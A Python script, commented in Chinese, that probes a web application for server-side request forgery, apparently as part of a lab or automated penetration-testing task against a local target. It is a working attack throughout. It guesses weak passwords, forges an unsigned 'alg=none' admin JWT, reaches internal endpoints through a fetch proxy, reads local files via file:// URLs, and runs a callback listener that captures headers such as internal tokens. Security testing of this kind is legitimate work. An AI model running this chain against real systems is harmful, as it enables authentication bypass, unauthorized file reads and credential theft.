# -*- coding: utf-8 -*-
"""SSRF 差分取证脚本（ARTEX 类 target 实测可用）

用法：
  1. 改 PORT / 凭证区
  2. 落盘到 Windows 绝对路径（不要放 /tmp，本机会映射到不存在的 D:\tmp）
  3. python D:\Artex\data\tasks\<id>\tmp\ssrf_probe.py

输出四段：身份、A 差分、B file://、C 回连外带。
"""
import base64, json, threading, http.server, socketserver, time
import urllib.request, urllib.parse

PORT = 8890                     # 只改这里
BASE = "http://127.0.0.1:%d" % PORT
OAST_PORT = 19021               # 本地回连监听端口

OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 关键：绕开本机代理


def req(path, token=None, timeout=10):
    url = path if path.startswith("http") else BASE + path
    h = {}
    if token:
        h["Authorization"] = "Bearer " + token
    r = urllib.request.Request(url, headers=h)
    try:
        with OPENER.open(r, timeout=timeout) as x:
            return x.status, x.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def b64(d):
    return base64.urlsafe_b64encode(d).rstrip(b"=").decode()


def jwt_none(payload):
    h = b64(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
    p = b64(json.dumps(payload, separators=(",", ":")).encode())
    return h + "." + p + "."


def login():
    for u, pw in (("alice", "alice123"), ("bob", "bob123")):
        body = json.dumps({"username": u, "password": pw}).encode()
        r = urllib.request.Request(BASE + "/api/login", data=body,
                                   headers={"Content-Type": "application/json"})
        try:
            with OPENER.open(r, timeout=8) as x:
                tok = json.loads(x.read().decode()).get("token")
                if tok:
                    print("[身份] 弱口令登录成功:", u)
                    return tok
        except Exception:
            pass
    print("[身份] 弱口令不中，回退 alg=none 伪造 JWT")
    return jwt_none({"sub": "admin", "role": "admin", "user": "admin"})


class _H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        print("[OAST] 收到回连:", self.path)
        for k, v in self.headers.items():
            print("        %s: %s" % (k, v))   # 注意 User-Agent / X-Internal-Token
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, *a):
        pass


def main():
    tok = login()

    # ---- A 差分：直连 vs 经 fetch ----
    print("\n=== A 直连 /api/internal/debug ===")
    print(req("/api/internal/debug", tok))
    print("=== A 经 /api/fetch 转发 ===")
    inner = BASE + "/api/internal/debug"
    print(req("/api/fetch?url=" + urllib.parse.quote(inner, safe=""), tok))

    # ---- B file:// 任意文件读 ----
    print("\n=== B file:///C:/Windows/win.ini ===")
    print(req("/api/fetch?url=" + urllib.parse.quote("file:///C:/Windows/win.ini", safe=""), tok))

    # ---- C 回连外带 ----
    srv = socketserver.TCPServer(("127.0.0.1", OAST_PORT), _H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    time.sleep(0.3)
    print("\n=== C 回连 http://127.0.0.1:%d/ping ===" % OAST_PORT)
    print(req("/api/fetch?url=" + urllib.parse.quote("http://127.0.0.1:%d/ping" % OAST_PORT, safe=""), tok))
    time.sleep(1.5)
    srv.shutdown()


if __name__ == "__main__":
    main()
